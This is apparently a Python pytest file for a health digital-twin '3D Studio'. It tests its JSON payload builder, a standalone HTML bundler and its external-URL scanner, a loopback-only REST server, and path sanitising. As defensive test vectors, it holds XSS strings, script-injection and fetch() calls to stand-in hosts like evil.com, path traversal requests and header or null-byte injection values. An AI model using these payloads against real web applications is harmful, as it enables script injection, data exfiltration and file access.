"""Comprehensive unit, API, bundler, CLI, and Node.js JS-engine tests for Pillar 5 (3D Studio)."""

from __future__ import annotations

import base64
import http.client
import json
from pathlib import Path
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
from typing import Any
from urllib.error import HTTPError
from urllib.request import Request, urlopen

import pytest

from human_worldmodel.studio3d import (
    HONEST_CALIBRATION_ABSTRACT,
    HONEST_CALIBRATION_SUBJECT,
    MAX_REQUEST_BODY_BYTES,
    STUDIO_ASSET_FILES,
    STUDIO_JS_ASSETS,
    STUDIO_PAYLOAD_SCHEMA_VERSION,
    build_studio_html,
    build_studio_payload,
    create_studio_server,
    dumps_strict_json,
    read_studio_asset,
    read_studio_asset_bytes,
    safe_basename,
    sanitize_json_value,
    serialize_embedded_json,
    validate_loopback_host,
    verify_zero_cdn_html,
    write_studio_html,
)
from human_worldmodel.studio3d.bundle import LIVE_SCRIPT_PACKS
from human_worldmodel.twin.store import TwinStore
from human_worldmodel.twin.updater import TwinUpdater

REPO_ROOT = Path(__file__).resolve().parents[1]
ASSETS_DIR = REPO_ROOT / "src" / "human_worldmodel" / "studio3d" / "assets"


def _http_json(
    url: str,
    *,
    method: str = "GET",
    body: bytes | dict[str, Any] | None = None,
    headers: dict[str, str] | None = None,
) -> tuple[int, dict[str, str], Any]:
    req_headers = dict(headers or {})
    data: bytes | None = None
    if isinstance(body, dict):
        data = json.dumps(body).encode("utf-8")
        req_headers.setdefault("Content-Type", "application/json")
    elif isinstance(body, bytes):
        data = body
        req_headers.setdefault("Content-Type", "application/json")

    req = Request(url, data=data, headers=req_headers, method=method)
    try:
        with urlopen(req, timeout=15) as resp:
            raw = resp.read()
            hdrs = {k.lower(): v for k, v in resp.headers.items()}
            ctype = hdrs.get("content-type", "")
            parsed = json.loads(raw.decode("utf-8")) if "application/json" in ctype else raw.decode("utf-8")
            return resp.status, hdrs, parsed
    except HTTPError as err:
        raw = err.read()
        hdrs = {k.lower(): v for k, v in err.headers.items()}
        ctype = hdrs.get("content-type", "")
        parsed = json.loads(raw.decode("utf-8")) if "application/json" in ctype else raw.decode("utf-8")
        return err.code, hdrs, parsed


@pytest.fixture()
def studio_server(tmp_path: Path):
    store_dir = tmp_path / "studio_store"
    srv = create_studio_server(store_dir, host="127.0.0.1", port=0, quiet=True)
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        yield srv, store_dir
    finally:
        srv.shutdown()
        srv.server_close()
        thread.join(timeout=5)


# ---------------------------------------------------------------------------
# 1. F5.1 StudioStatePayload v1.0.0 (payload.py)
# ---------------------------------------------------------------------------


def test_payload_empty_store_non_mutating_and_honest_abstraction(tmp_path: Path) -> None:
    missing_dir = tmp_path / "nonexistent_store"
    payload = build_studio_payload(missing_dir, mode="live_studio", days=7)

    # Strictly non-mutating: directory must not be created on disk
    assert not missing_dir.exists()
    assert payload["schema_version"] == STUDIO_PAYLOAD_SCHEMA_VERSION
    assert payload["mode"] == "live_studio"
    assert payload["subject"]["has_store"] is False

    # Safety & ALARA notices
    safety = payload["safety"]
    assert "non-diagnostic" in safety["non_diagnostic_notice"].lower() or "research" in safety["non_diagnostic_notice"].lower()
    assert "alara" in safety["alara_notice"].lower()
    assert safety["drift_status"] == "OK"
    assert isinstance(safety["next_measurement_recommendations"], list)

    # All 5 scale views present with honest L0 / Abstract / Surrogate tags
    sv = payload["scale_views"]
    for key in ("L1_surface", "L2_musculoskeletal", "L3_organs_fem", "L4_neural", "L5_cellular"):
        assert key in sv
        assert sv[key]["calibration_status"] == HONEST_CALIBRATION_ABSTRACT
        assert sv[key]["upgrade_hint"]

    # L5 cellular must contain all 6 pathway nodes and 7 directed edges
    l5 = sv["L5_cellular"]
    pw_ids = [p["id"] for p in l5["pathways"]]
    assert pw_ids == ["insulin_receptor", "glut4", "ampk", "mtor", "nfkb", "nrf2"]
    assert len(l5["pathway_edges"]) == 7
    for pw in l5["pathways"]:
        assert pw["calibration_status"] == HONEST_CALIBRATION_ABSTRACT
        assert 0.0 <= pw["activity"] <= 1.0
        assert "ct" not in pw["upgrade_hint"].lower().split()

    # 24-pt intraday waveforms
    wf = payload["intraday_waveforms"]
    for field in ("hours", "glucose_mg_dl", "heart_rate_bpm", "systolic_bp_mmhg", "atp_flux"):
        assert len(wf[field]) == 24

    # 10 body systems & 9 built-in plugins & 7 evolution slots
    assert len(payload["body_systems"]) == 10
    assert len(payload["plugins"]) >= 9
    assert len(payload["evolution_slots"]) == 7

    # RFC 8259 strict JSON round-trip
    raw_json = dumps_strict_json(payload)
    assert json.loads(raw_json)["schema_version"] == "1.0.0"


def test_payload_populated_store_upgrades_fidelity_and_zero_phi_basenames(tmp_path: Path) -> None:
    store_dir = tmp_path / "pop_store"
    store = TwinStore(store_dir, subject_pseudonym="SUBJ-M4TEST01")
    updater = TwinUpdater(store)
    updater.ingest_dict(
        {
            "modality": "mri",
            "observed_at": "2026-04-01T09:00:00+00:00",
            "metrics": {
                "liver_fat_pdff_pct": 12.4,
                "skeletal_muscle_mass_kg": 35.5,
                "lumbar_l4_l5_disc_height_mm": 10.8,
                "bone_density_t_score": 0.4,
            },
        },
        source_name="/private/hospital/nested_dir/snuh_mri_metrics.json",
    )
    # Register a synthetic STL surface mesh in TwinStore
    mesh_file = tmp_path / "liver_seg.stl"
    mesh_file.write_text("solid liver\nendsolid liver\n", encoding="utf-8")
    store.register_mesh_asset("organ_liver", mesh_file, modality="mri", fmt="stl", volume_ml=1480.0, fidelity="L2")

    # Add 3 consecutive 95% CI escapes to trigger RECALIBRATION_REQUIRED drift alert
    for i in range(3):
        store.record_vvuq_residual(
            f"2026-04-0{i + 2}T09:00:00+00:00",
            "fasting_glucose_mg_dl",
            predicted=90.0,
            actual=135.0,
            ci90_low=82.0,
            ci90_high=98.0,
            ci95_low=80.0,
            ci95_high=100.0,
        )
    store.save()

    payload = build_studio_payload(store_dir, mode="live_studio", days=7)
    assert payload["subject"]["has_store"] is True
    assert payload["subject"]["subject_pseudonym"] == "SUBJ-M4TEST01"
    assert payload["scale_views"]["L3_organs_fem"]["calibration_status"] == HONEST_CALIBRATION_SUBJECT
    assert payload["scale_views"]["L2_musculoskeletal"]["fidelity_tier"] == "L2"
    # Unassimilated L5 intracellular cellular plugin must STILL stay honestly Abstract / Surrogate!
    assert payload["scale_views"]["L5_cellular"]["calibration_status"] == HONEST_CALIBRATION_ABSTRACT
    # Drift alert surfaced
    assert payload["safety"]["drift_status"] == "RECALIBRATION_REQUIRED"
    assert len(payload["safety"]["drift_alerts"]) >= 1
    assert payload["vvuq"]["residuals_count"] == 3

    # Zero-PHI: lineage sources & anatomical_meshes must NEVER leak host absolute directories
    for src in payload["lineage"]["ingested_sources"]:
        assert "/" not in src["source"] and "\\" not in src["source"]
        assert src["source"] == "snuh_mri_metrics.json"
    assert len(payload["anatomical_meshes"]) == 1
    assert payload["anatomical_meshes"][0]["filename"] == "liver_seg.stl"
    assert "mesh_path" not in payload["anatomical_meshes"][0]
    assert str(tmp_path) not in dumps_strict_json(payload)


def test_payload_macro_blood_lab_keeps_l5_nfkb_honestly_abstract(tmp_path: Path) -> None:
    store_dir = tmp_path / "blood_only_store"
    store = TwinStore(store_dir, subject_pseudonym="SUBJ-L5HONEST")
    updater = TwinUpdater(store)
    updater.ingest_dict(
        {
            "modality": "blood_lab",
            "observed_at": "2026-04-05T08:00:00+00:00",
            "metrics": {
                "hs_crp_mg_l": 1.8,
                "fasting_glucose_mg_dl": 96.0,
            },
        },
        source_name="snuh_checkup_labs.json",
    )
    store.save()

    payload = build_studio_payload(store_dir, mode="live_studio", days=7)
    l5 = payload["scale_views"]["L5_cellular"]
    assert l5["calibration_status"] == HONEST_CALIBRATION_ABSTRACT

    pathways_by_id = {pw["id"]: pw for pw in l5["pathways"]}
    assert len(pathways_by_id) == 6
    nfkb = pathways_by_id["nfkb"]
    assert nfkb["fidelity_tier"] == "L1"
    assert nfkb["calibration_status"] == HONEST_CALIBRATION_ABSTRACT
    assert "abstract / surrogate" in nfkb["upgrade_hint"].lower()
    for pw in l5["pathways"]:
        assert pw["calibration_status"] == HONEST_CALIBRATION_ABSTRACT

    # Multi-omics calibration upgrades L5 intracellular signaling to L4 Subject-Calibrated
    updater.ingest_dict(
        {
            "modality": "multiomics",
            "observed_at": "2026-04-06T08:00:00+00:00",
            "metrics": {"oxidative_stress_sensitivity": 1.05},
        },
        source_name="snuh_multiomics_panel.json",
    )
    store.save()

    payload_omics = build_studio_payload(store_dir, mode="live_studio", days=7)
    l5_omics = payload_omics["scale_views"]["L5_cellular"]
    assert l5_omics["calibration_status"] == HONEST_CALIBRATION_SUBJECT
    omics_by_id = {pw["id"]: pw for pw in l5_omics["pathways"]}
    assert omics_by_id["nfkb"]["fidelity_tier"] == "L4"
    assert omics_by_id["nfkb"]["calibration_status"] == HONEST_CALIBRATION_SUBJECT


def test_payload_sanitize_json_strict_rfc8259(tmp_path: Path) -> None:
    dirty = {
        "nan_val": float("nan"),
        "inf_val": float("inf"),
        "neg_inf": float("-inf"),
        "flag": True,
        "path": tmp_path / "subdir" / "example.stl",
    }
    clean = sanitize_json_value(dirty)
    assert clean["nan_val"] is None
    assert clean["inf_val"] is None
    assert clean["neg_inf"] is None
    assert clean["flag"] is True
    assert clean["path"] == "example.stl"
    # Must serialize strictly with allow_nan=False
    dumped = dumps_strict_json(dirty)
    assert "NaN" not in dumped and "Infinity" not in dumped


# ---------------------------------------------------------------------------
# 2. F5.5 Standalone Zero-CDN HTML Bundler (bundle.py)
# ---------------------------------------------------------------------------


def test_bundle_standalone_and_live_zero_cdn_and_xss_safe(tmp_path: Path) -> None:
    payload = build_studio_payload(None, mode="standalone_export", days=7)
    # Inject adversarial XSS strings into payload
    payload["subject"]["subject_pseudonym"] = "</script><script>alert(1)</script><!--comment-->\u2028\u2029"

    escaped = serialize_embedded_json(payload)
    assert "</script>" not in escaped
    assert "<\\/script>" in escaped
    assert "<!--" not in escaped
    assert "\\u003c!--" in escaped
    assert "--\\u003e" in escaped

    standalone_html = build_studio_html(payload, standalone=True)
    assert verify_zero_cdn_html(standalone_html) == []
    assert "window.__HWM_INITIAL_STATE__" in standalone_html
    assert "window.__HWM_STUDIO_CONFIG__" in standalone_html
    for js_name in STUDIO_JS_ASSETS:
        assert f'data-hwm-asset="{js_name}"' in standalone_html
    assert "https://" not in standalone_html.lower()
    assert "http://" not in standalone_html.lower()

    live_html = build_studio_html(payload, standalone=False, api_base="")
    assert verify_zero_cdn_html(live_html) == []
    assert '<link rel="stylesheet" href="/assets/studio.css">' in live_html
    assert '<script src="/assets/hwm_studio_app.js"></script>' in live_html
    poster = base64.b64encode((ASSETS_DIR / "whole.webp").read_bytes()).decode("ascii")
    for document in (live_html, standalone_html):
        assert document.count('<section id="hwm-opening"') == 1
        assert f'src="data:image/webp;base64,{poster}"' in document
        assert document.index('id="hwm-opening"') < document.index('id="hwm-studio-root"')

    out_file = write_studio_html(payload, tmp_path / "out" / "studio_snapshot.html", standalone=True)
    assert out_file.exists()
    assert out_file.stat().st_size > 40_000

    # Asset traversal guard
    with pytest.raises(ValueError):
        read_studio_asset("../payload.py")
    with pytest.raises(ValueError):
        read_studio_asset("unknown_asset.js")


def test_zero_cdn_scan_keeps_packed_table_edges_and_surrounding_code() -> None:
    data = "ABcd0123+/" * 1000
    tables = f'const mesh = "{data}=="; const map = {{tex:\t\'{data}=\'}};'
    assert verify_zero_cdn_html(tables) == []
    cases = {
        "external_js_fetch": "fetch('//example.invalid')",
        "external_js_import": "import(`//example.invalid`)",
        "external_js_src_assign": f'image.src = "//{data}";',
        "external_js_xhr_open": 'xhr.open("' + "A" * 9000 + '", "//example.invalid");',
        "external_css_url": "background:URL(//example.invalid)",
        "external_css_import": "@import '//example.invalid';",
        "external_http_url": f'const label = "{data}https://example.invalid/{data}";',
        "external_ws_url": "new WebSocket('wss://example.invalid')",
        "external_media_src": f'<img src="//{data}">',
    }
    for expected, code in cases.items():
        for snippet in (code + tables, tables + code + tables, tables + code):
            errors = verify_zero_cdn_html(snippet)
            assert any(expected in error for error in errors), expected


def test_zero_cdn_scan_handles_multiple_bootstraps_between_large_scripts() -> None:
    data = "A" * 16384
    script = f'<script>const mesh = "{data}";</script>'
    bootstrap = (
        '<script data-hwm-bootstrap="1">\n'
        'window.__HWM_INITIAL_STATE__ = {"note":"https://example.invalid"};\n'
        "</script>"
    )
    assert verify_zero_cdn_html(script + bootstrap + script + bootstrap + script) == []
    mixed = bootstrap.replace("</script>", 'fetch(\n"//example.invalid");\n</script>')
    errors = verify_zero_cdn_html(script + bootstrap + script + mixed + script)
    assert any("bootstrap_non_json_statement" in error for error in errors)
    assert any("external_js_fetch" in error for error in errors)
    assert not any("external_http_url" in error for error in errors)


# ---------------------------------------------------------------------------
# 3. F5.6 Localhost REST Server (server.py)
# ---------------------------------------------------------------------------


def test_server_loopback_host_validation() -> None:
    assert validate_loopback_host("127.0.0.1") == "127.0.0.1"
    assert validate_loopback_host("localhost") == "localhost"
    assert validate_loopback_host("::1") == "::1"
    assert validate_loopback_host("[::1]") == "::1"
    with pytest.raises(ValueError, match="non-loopback"):
        validate_loopback_host("0.0.0.0")
    with pytest.raises(ValueError, match="non-loopback"):
        validate_loopback_host("192.168.1.50")


def test_local_server_batches_the_same_scripts_in_source_order(studio_server) -> None:
    srv, _ = studio_server
    base = srv.server_url
    status, _, page = _http_json(f"{base}/")
    assert status == 200
    names = re.findall(r'<script src="/assets/([^"]+)"></script>', page)
    assert 1 < len(names) <= 36
    assert names[-1] == "hwm_studio_app.js"
    assert "hwm_atlas_data.js" in names
    assert [member for name in names for member in LIVE_SCRIPT_PACKS.get(name, (name,))] == list(STUDIO_JS_ASSETS)
    assert verify_zero_cdn_html(page) == []
    for pack, members in LIVE_SCRIPT_PACKS.items():
        url = f"{base}/assets/{pack}"
        with urlopen(url, timeout=15) as response:
            assert response.headers.get_content_type() == "application/javascript"
            content = response.read()
        assert content == b"\n;\n".join(map(read_studio_asset_bytes, members))
        with urlopen(Request(url, method="HEAD"), timeout=15) as response:
            assert int(response.headers["Content-Length"]) == len(content)
            assert not response.read()
    assert _http_json(f"{base}/assets/hwm_modules_999999.js")[0] == 404


def test_server_rest_routes_security_and_non_mutation(studio_server) -> None:
    srv, store_dir = studio_server
    base = srv.server_url

    # 1. GET /api/health (must NOT create store dir)
    status, hdrs, data = _http_json(f"{base}/api/health")
    assert status == 200
    assert hdrs.get("x-content-type-options") == "nosniff"
    assert data["status"] == "ok"
    assert data["has_store"] is False
    assert data["loopback_only"] is True
    assert not store_dir.exists()

    # 2. GET / and GET /assets/*
    status, hdrs, html_body = _http_json(f"{base}/")
    assert status == 200
    assert "text/html" in hdrs["content-type"]
    assert "/assets/hwm_studio_app.js" in html_body

    for asset in STUDIO_ASSET_FILES:
        st, h, body = _http_json(f"{base}/assets/{asset}")
        assert st == 200
        assert len(body) > 100
        if asset.endswith(".js"):
            assert "javascript" in h["content-type"]
        else:
            assert "text/css" in h["content-type"]

    # 3. Path traversal -> 403 (using raw http.client to avoid URL normalization!)
    for bad_path in ("/assets/../../pyproject.toml", "/assets/%2e%2e/pyproject.toml", "/assets/sub/file.js"):
        conn = http.client.HTTPConnection("127.0.0.1", srv.actual_port, timeout=10)
        conn.request("GET", bad_path)
        resp = conn.getresponse()
        resp.read()
        conn.close()
        assert resp.status == 403, f"Expected 403 for {bad_path}, got {resp.status}"

    # 4. Unknown asset -> 404
    st, _, err = _http_json(f"{base}/assets/does_not_exist.js")
    assert st == 404
    assert err["error"] == "asset_not_found"

    # 5. GET /api/state & /api/snapshot
    st, _, state_data = _http_json(f"{base}/api/state?days=7")
    assert st == 200
    assert state_data["schema_version"] == "1.0.0"
    st_snap, _, snap_data = _http_json(f"{base}/api/snapshot?days=7")
    assert st_snap == 200
    assert snap_data["schema_version"] == "1.0.0"

    # 6. POST /api/simulate (non-mutating + physics response + invalid input 400)
    st_low, _, sim_low = _http_json(
        f"{base}/api/simulate",
        method="POST",
        body={"days": 5, "intervention": {"resistance_load_bw": 0.1, "exercise_intensity": 0.3}},
    )
    st_hi, _, sim_hi = _http_json(
        f"{base}/api/simulate",
        method="POST",
        body={"days": 5, "intervention": {"resistance_load_bw": 1.6, "exercise_intensity": 0.8}},
    )
    assert st_low == 200 and st_hi == 200
    assert not store_dir.exists()  # Strictly non-mutating!
    assert (
        sim_hi["payload"]["scale_views"]["L3_organs_fem"]["l4_l5_disc_von_mises_mpa"]
        > sim_low["payload"]["scale_views"]["L3_organs_fem"]["l4_l5_disc_von_mises_mpa"]
    )
    assert (
        sim_hi["payload"]["scale_views"]["L2_musculoskeletal"]["lumbar_l4_l5_compression_n"]
        > sim_low["payload"]["scale_views"]["L2_musculoskeletal"]["lumbar_l4_l5_compression_n"]
    )

    # Reject NaN and bool in POST /api/simulate -> 400
    st_nan, _, _ = _http_json(
        f"{base}/api/simulate",
        method="POST",
        body=b'{"intervention": {"resistance_load_bw": NaN}}',
    )
    assert st_nan == 400
    st_bool, _, _ = _http_json(
        f"{base}/api/simulate",
        method="POST",
        body={"intervention": {"resistance_load_bw": True}},
    )
    assert st_bool == 400

    # 7. POST /api/optimize on baseline (non-mutating & non-empty Pareto frontier)
    st_opt0, _, opt_data0 = _http_json(
        f"{base}/api/optimize",
        method="POST",
        body={"days": 7, "budget": 16, "seed": 42},
    )
    assert st_opt0 == 200
    assert not store_dir.exists()  # Strictly non-mutating!
    assert len(opt_data0["pareto_front"]) >= 1
    assert "safety_margins" in opt_data0

    # 8. POST /api/assimilate (persists & upgrades fidelity)
    st_ass, _, ass_data = _http_json(
        f"{base}/api/assimilate",
        method="POST",
        body={
            "source_name": "snuh_mri_session.json",
            "modality": "mri",
            "metrics": {
                "liver_fat_pdff_pct": 14.5,
                "fasting_glucose_mg_dl": 102.0,
                "skeletal_muscle_mass_kg": 36.2,
            },
        },
    )
    assert st_ass == 200
    assert ass_data["report"]["observations_ingested"] == 3
    assert store_dir.exists()
    assert ass_data["payload"]["scale_views"]["L3_organs_fem"]["calibration_status"] == HONEST_CALIBRATION_SUBJECT
    assert ass_data["payload"]["scale_views"]["L3_organs_fem"]["liver_fat_pdff_pct"] > 5.0

    # Verify persistence via GET /api/health
    _, _, health_after = _http_json(f"{base}/api/health")
    assert health_after["has_store"] is True

    # 9. POST /api/optimize after assimilation must NOT mutate observations_count
    obs_before = TwinStore(store_dir).data["observations_count"]
    st_opt, _, opt_data = _http_json(
        f"{base}/api/optimize",
        method="POST",
        body={"days": 7, "budget": 10, "seed": 42},
    )
    assert st_opt == 200
    assert "pareto_front" in opt_data
    assert "safety_margins" in opt_data
    assert TwinStore(store_dir).data["observations_count"] == obs_before

    # 9. GET /api/export/html (standalone attachment + zero-CDN)
    st_exp, exp_hdrs, exp_html = _http_json(f"{base}/api/export/html?days=5")
    assert st_exp == 200
    assert "attachment" in exp_hdrs.get("content-disposition", "")
    assert verify_zero_cdn_html(exp_html) == []
    assert "window.__HWM_INITIAL_STATE__" in exp_html

    # 10. 405 Method Not Allowed on wrong verbs
    st_405_a, h_405_a, _ = _http_json(f"{base}/api/health", method="POST", body={})
    assert st_405_a == 405 and h_405_a.get("allow") == "GET"
    st_405_b, h_405_b, _ = _http_json(f"{base}/api/simulate", method="GET")
    assert st_405_b == 405 and h_405_b.get("allow") == "POST"
    st_405_c, h_405_c, _ = _http_json(f"{base}/api/state", method="DELETE")
    assert st_405_c == 405 and h_405_c.get("allow") == "GET"

    # 11. 413 Payload Too Large (> 2 MiB)
    conn = http.client.HTTPConnection("127.0.0.1", srv.actual_port, timeout=10)
    conn.putrequest("POST", "/api/simulate")
    conn.putheader("Content-Type", "application/json")
    conn.putheader("Content-Length", str(MAX_REQUEST_BODY_BYTES + 1024))
    conn.endheaders()
    resp = conn.getresponse()
    resp.read()
    conn.close()
    assert resp.status == 413
    assert resp.getheader("Connection", "").lower() == "close"


def test_iter2_security_zero_phi_windows_paths_api_base_and_embedded_json_dos(tmp_path: Path) -> None:
    # 1. Cross-platform safe_basename unit checks
    assert safe_basename(r"C:\Users\RealPersonName\Documents\lab_panel.json") == "lab_panel.json"
    assert safe_basename("/private/hospital/dir/mri.stl") == "mri.stl"
    assert safe_basename("..", default="fallback.json") == "fallback.json"
    assert safe_basename(".", default="fallback.json") == "fallback.json"
    assert safe_basename("evil\x00name.json", default="fallback.json") == "fallback.json"
    assert safe_basename("bad\nname.json", default="fallback.json") == "fallback.json"
    assert safe_basename("C:\\", default="fallback.json") == "fallback.json"

    # 2. Windows path in TwinStore mesh_assets & ingested_sources never leaks host dir/username
    store_dir = tmp_path / "win_store"
    store = TwinStore(store_dir, subject_pseudonym="SUBJ-WIN01")
    updater = TwinUpdater(store)
    updater.ingest_dict(
        {"modality": "blood_lab", "observed_at": "2026-04-05T09:00:00+00:00", "metrics": {"hs_crp_mg_l": 0.9}},
        source_name=r"C:\Users\RealPersonName\Documents\lab_panel.json",
    )
    # Manually inject a Windows-formatted mesh_path in manifest to test _sanitize_meshes
    mesh_file = tmp_path / "liver_win.stl"
    mesh_file.write_text("solid liver\nendsolid liver\n", encoding="utf-8")
    store.register_mesh_asset("organ_liver", mesh_file, modality="mri", fmt="stl", volume_ml=1450.0, fidelity="L2")
    for row in store.data.get("anatomical_meshes", []):
        row["mesh_path"] = r"C:\Users\RealPersonName\MRIs\liver_win.stl"
    store.save()

    payload = build_studio_payload(store_dir, mode="live_studio", days=3)
    dumped = dumps_strict_json(payload)
    assert "RealPersonName" not in dumped
    assert payload["lineage"]["ingested_sources"][0]["source"] == "lab_panel.json"
    assert payload["anatomical_meshes"][0]["filename"] == "liver_win.stl"

    # 3. api_base XSS and external URL rejection in build_studio_html
    for bad_base in (
        '"><script>alert(1)</script><x y="',
        "https://evil.example.com",
        "http://evil.example.com",
        "//evil.example.com",
        "javascript:alert(1)",
        "data:text/html,hi",
        "/studio/../../etc",
        "/studio\nX-Injected: 1",
    ):
        with pytest.raises(ValueError):
            build_studio_html(payload, standalone=False, api_base=bad_base)

    # Valid relative api_base succeeds
    rel_html = build_studio_html(payload, standalone=False, api_base="/studio/")
    assert '<link rel="stylesheet" href="/studio/assets/studio.css">' in rel_html
    assert '<script src="/studio/assets/hwm_studio_app.js"></script>' in rel_html
    assert verify_zero_cdn_html(rel_html) == []

    # 4. Embedded payload strings with URL-bearing HTML/CSS fragments must NOT trigger false-positive 500
    vectors = [
        "<img src='https://evil.com/x.png'>",
        "<script src='https://cdn.example.com/a.js'></script>",
        "<link href='https://evil.com/x.css'>",
        "url('https://evil.com/bg.png')",
        "@import 'https://evil.com/a.css'",
    ]
    for vec in vectors:
        p = build_studio_payload(None, mode="standalone_export", days=3)
        p["subject"]["subject_pseudonym"] = vec
        escaped = serialize_embedded_json(p)
        assert "<img" not in escaped.lower()
        assert "<script" not in escaped.lower()
        assert "<link" not in escaped.lower()
        assert "</script>" not in escaped.lower()
        rendered = build_studio_html(p, standalone=True)
        assert verify_zero_cdn_html(rendered) == []
        rendered_live = build_studio_html(p, standalone=False)
        assert verify_zero_cdn_html(rendered_live) == []

    # Real external tags or CSS URLs outside bootstrap JSON must STILL fail strictly!
    assert verify_zero_cdn_html('<script src="https://cdn.example.com/three.min.js"></script>') != []
    assert verify_zero_cdn_html("<style>body { background: url('https://cdn.example.com/bg.png'); }</style>") != []
    assert verify_zero_cdn_html("<style>@import 'https://cdn.example.com/font.css';</style>") != []


def test_iter2_server_atomic_assimilate_toxic_inputs_favicon_and_head(tmp_path: Path) -> None:
    store_dir = tmp_path / "atomic_store"
    srv = create_studio_server(store_dir, host="127.0.0.1", port=0, quiet=True)
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        base = srv.server_url

        # 1. GET /favicon.ico -> 204 & HEAD /api/health -> 200 empty body
        conn = http.client.HTTPConnection("127.0.0.1", srv.actual_port, timeout=10)
        conn.request("GET", "/favicon.ico")
        r_fav = conn.getresponse()
        fav_body = r_fav.read()
        assert r_fav.status == 204 and fav_body == b""

        conn.request("HEAD", "/api/health")
        r_head = conn.getresponse()
        head_body = r_head.read()
        assert r_head.status == 200 and head_body == b""
        assert r_head.getheader("X-Content-Type-Options") == "nosniff"

        conn.request("HEAD", "/api/simulate")
        r_h405 = conn.getresponse()
        assert r_h405.status == 405 and r_h405.getheader("Allow") == "POST"
        assert r_h405.read() == b""
        conn.close()

        # 2. Toxic POST /api/assimilate inputs must return HTTP 400, ZERO disk mutation, ZERO path leaks
        toxic_cases = [
            {"csv": "metric,value\nfasting_glucose_mg_dl,NaN\n"},
            {"csv": "metric,value\nfasting_glucose_mg_dl,Infinity\n"},
            {"csv": "metric,value\nfasting_glucose_mg_dl,abc\n"},
            {"payload": {"resourceType": "Observation", "valueQuantity": {"value": "abc"}}},
            {
                "payload": {
                    "resourceType": "Observation",
                    "effectiveDateTime": "2026-04-01T00:00:00Z",
                    "code": {"coding": [{"code": "2345-7"}]},
                    "valueQuantity": {"value": "abc"},
                }
            },
            {"source_name": "evil\x00name.csv", "csv": "metric,value\nfasting_glucose_mg_dl,90\n"},
            {"source_name": "evil\x00name.json", "metrics": {"fasting_glucose_mg_dl": 90}},
            {"source_name": "bad\nline.json", "metrics": {"fasting_glucose_mg_dl": 90}},
            {"source_name": "a" * 300 + ".csv", "csv": "metric,value\nfasting_glucose_mg_dl,90\n"},
            {"source_name": "junk.json", "metrics": {"totally_unknown_metric_xyz": 42.0}},
            {"payload": {"completely_unknown_key": 123}},
        ]
        for body in toxic_cases:
            st, _, err = _http_json(f"{base}/api/assimilate", method="POST", body=body)
            assert st == 400, f"Expected 400 for {body}, got {st}: {err}"
            assert "/tmp/" not in json.dumps(err)
            assert str(tmp_path) not in json.dumps(err)
            assert not store_dir.exists(), f"Failed 400 request mutated disk for {body}!"

        # 3. Valid Windows-path assimilation succeeds and strips host directory/username
        st_ok, _, ok_data = _http_json(
            f"{base}/api/assimilate",
            method="POST",
            body={
                "source_name": r"C:\Users\RealPersonName\Documents\lab_panel.json",
                "modality": "blood_lab",
                "metrics": {"hs_crp_mg_l": 0.9},
            },
        )
        assert st_ok == 200
        assert ok_data["report"]["source_name"] == "lab_panel.json"
        assert "RealPersonName" not in json.dumps(ok_data)
        assert ok_data["payload"]["lineage"]["ingested_sources"][0]["source"] == "lab_panel.json"

        # 4. Subsequent 400 on existing store must NOT append a 0-obs lineage row!
        sources_before = len(TwinStore(store_dir).list_ingested_sources())
        st_bad2, _, _ = _http_json(
            f"{base}/api/assimilate",
            method="POST",
            body={"source_name": "junk2.json", "metrics": {"totally_unknown_metric_xyz": 99.0}},
        )
        assert st_bad2 == 400
        assert len(TwinStore(store_dir).list_ingested_sources()) == sources_before
    finally:
        srv.shutdown()
        srv.server_close()
        thread.join(timeout=5)


def test_iter3_zero_cdn_bootstrap_hardening_and_drive_prefix() -> None:
    # 1. All 6 Challenger 1 verify_zero_cdn_html() bypass vectors + malformed bootstrap blocks must fail!
    bypass_vectors = [
        # (1) Spoofed bootstrap block with external fetch()
        '<script data-hwm-bootstrap="1">\nfetch("https://evil.com/a.js");\n</script>',
        # (2a) Spoofed bootstrap assignment with non-JSON fetch()
        '<script data-hwm-bootstrap="1">\nwindow.__HWM_INITIAL_STATE__ = fetch("https://evil.com/a.js");\n</script>',
        # (2b) Spoofed bootstrap assignment with non-JSON alert(1)
        '<script data-hwm-bootstrap="1">\nwindow.__HWM_INITIAL_STATE__ = alert(1);\n</script>',
        # (3) Valid bootstrap JSON assignment + piggybacked external fetch()
        '<script data-hwm-bootstrap="1">\nwindow.__HWM_INITIAL_STATE__ = {"ok": 1};\nfetch("https://evil.com/leak");\n</script>',
        # (4) Dynamic script injection inside bootstrap block
        '<script data-hwm-bootstrap="1">\nconst s=document.createElement("script"); s.src="https://evil.com/a.js";\n</script>',
        # (5) Unescaped </script> breakout inside bootstrap block
        '<script data-hwm-bootstrap="1">\nwindow.__HWM_INITIAL_STATE__ = {"x": "</script><script>alert(1)</script>"};\n</script>',
        # (6a) Non-bootstrap external JS fetch()
        '<script>fetch("https://evil.com/a.js")</script>',
        # (6b) Non-bootstrap dynamic import()
        '<script>import("https://cdn.example.com/three.module.js")</script>',
        # (6c) Non-bootstrap XHR .open() and src= assignment
        '<script>xhr.open("GET", "https://evil.com/data");</script>',
        '<script>const img = new Image(); img.src = "//evil.com/pixel.gif";</script>',
        # (7) Empty, unclosed, non-finite NaN, or src-bearing bootstrap blocks
        '<script data-hwm-bootstrap="1"></script>',
        '<script data-hwm-bootstrap="1">\nwindow.__HWM_INITIAL_STATE__ = {"ok": 1};',
        '<script data-hwm-bootstrap="1">\nwindow.__HWM_INITIAL_STATE__ = NaN;\n</script>',
        '<script data-hwm-bootstrap="1" src="/local.js">\nwindow.__HWM_INITIAL_STATE__ = {"ok": 1};\n</script>',
    ]
    for snippet in bypass_vectors:
        violations = verify_zero_cdn_html(snippet)
        assert violations, f"verify_zero_cdn_html() failed to flag bypass vector: {snippet!r}"

    # 2. Benign pure-JSON payload strings containing URL/HTML/JS fragments serialized via build_studio_html() still pass!
    benign_payload = build_studio_payload(None, mode="standalone_export", days=3)
    benign_payload["subject"]["subject_pseudonym"] = "<img src='https://evil.com/x.png'> url('https://evil.com/bg.png')"
    benign_payload["disclaimer"] = 'fetch("https://evil.com/x") import("https://cdn.example.com/a.js")'
    assert verify_zero_cdn_html(build_studio_html(benign_payload, standalone=True)) == []
    assert verify_zero_cdn_html(build_studio_html(benign_payload, standalone=False)) == []

    # 3. Drive-relative Windows paths strip single-letter drive prefix cleanly
    assert safe_basename("C:labs.json") == "labs.json"
    assert safe_basename("d:scan.stl") == "scan.stl"
    assert safe_basename("C:.", default="fallback.json") == "fallback.json"
